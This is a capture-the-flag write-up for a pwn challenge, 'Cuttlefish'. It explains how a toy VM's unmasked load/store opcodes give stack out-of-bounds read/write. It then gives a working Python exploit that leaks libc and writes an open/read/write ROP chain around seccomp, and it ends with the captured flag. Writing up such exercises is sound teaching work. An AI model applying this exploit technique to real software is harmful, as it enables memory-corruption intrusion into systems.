# BYPASS CTF 2026-27 Quals - [Pwn] Cuttlefish

| Category | Points | Solved |
|---|---|---|
| Pwn | 100 | 2026-12-27 10:15 KST |

### Description

> A small virtual machine runs whatever program you feed it. There is no shell to pop here — read the flag out of `/flag.txt` on the server.
>
> `nc <server> 9103`

<br>

### Analysis

The binary is a stripped PIE with Full RELRO, canary and NX, and seccomp on top of that.

`execve` is blocked, and only `open`, `read`, `write`, `close` and `exit` are allowed.

So instead of getting a shell, I had to read `/flag.txt` directly and send it out.

main takes a 4-byte length, reads that much into a malloc buffer and passes it to the VM executor.

The VM keeps registers `r[0..7]` and memory `mem[0..31]` on the stack and loops over opcodes.

There are load/mov/add/sub/xor, `30 a b` (`r[a]=mem[r[b]]`), `31 a b` (`mem[r[a]]=r[b]`), and input/output.

op20/op21 cut the index with `&0x1f`, but op30/op31 use the register value as the index as it is.

The mask is missing.

![The op31 handler. There is no mask on the index](img/03.png)

This gives arbitrary read/write relative to the stack.

<br>

### Exploit

I measured the slots, and `mem[45]` held `libc+0x29d90` (the return address of main) and `mem[39]` held the return address of the VM.

I leaked `mem[45]` with op30 to get the libc base, and wrote a ROP chain from `mem[39]` on with op31.

It is an ordinary chain that takes the path with `read` and sends out the flag with `open`, `read` and `write`.

It worked right away locally.

![Testing the chain locally](img/04.png)

<br>

### Rabbit Hole

But on the remote, nothing came out after `ink loaded. running.`.

The base and the gadgets were the same as local, but `read` hung on the fd that `open` returned.

It turned out that the inherited fds 3 and 4 were blocking sockets, so the fd returned by `open` was not 3.

There was no gadget to move `rax` into `rdi`, so after reading the path I freed them with `close(3)` and `close(4)` and made `open` get fd 3.

I left fd 1, used for output, as it was.

```python
def wr(idx,val,rel):            # mem[idx] = (base+val) or const. op12 add / op31 store
    b=(LD(2,val)+OP(0x12,2,0)) if rel else LD(2,val)
    return b+LD(1,idx)+OP(0x31,1,2)

prog = LD(1,45)+OP(0x30,0,1)+LD(2,0x29d90)+OP(0x13,0,2)   # r0 = mem[45]-0x29d90 = libc base
chain=[Gg('pop_rdi'),C(0),Gg('pop_rsi'),O(PATH),Gg('pop_rdx_rbx'),C(0x20),C(0),Gg('read'),
       Gg('pop_rdi'),C(3),Gg('close'), Gg('pop_rdi'),C(4),Gg('close'),     # free the inherited fds
       Gg('pop_rdi'),O(PATH),Gg('pop_rsi'),C(0),Gg('open'),                # open -> fd 3
       Gg('pop_rdi'),C(3),Gg('pop_rsi'),O(CONT),Gg('pop_rdx_rbx'),C(0x100),C(0),Gg('read'),
       Gg('pop_rdi'),C(1),Gg('pop_rsi'),O(CONT),Gg('pop_rdx_rbx'),C(0x100),C(0),Gg('write'),
       Gg('cleanexit')]
idx=39
for val,rel in chain: prog+=wr(idx,val,rel); idx+=1
p.send(struct.pack('<I',len(prog))+prog+b'/flag.txt\0')
```

![Getting the flag from the remote](img/06.png)

flag is

***BYPASS\_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}***
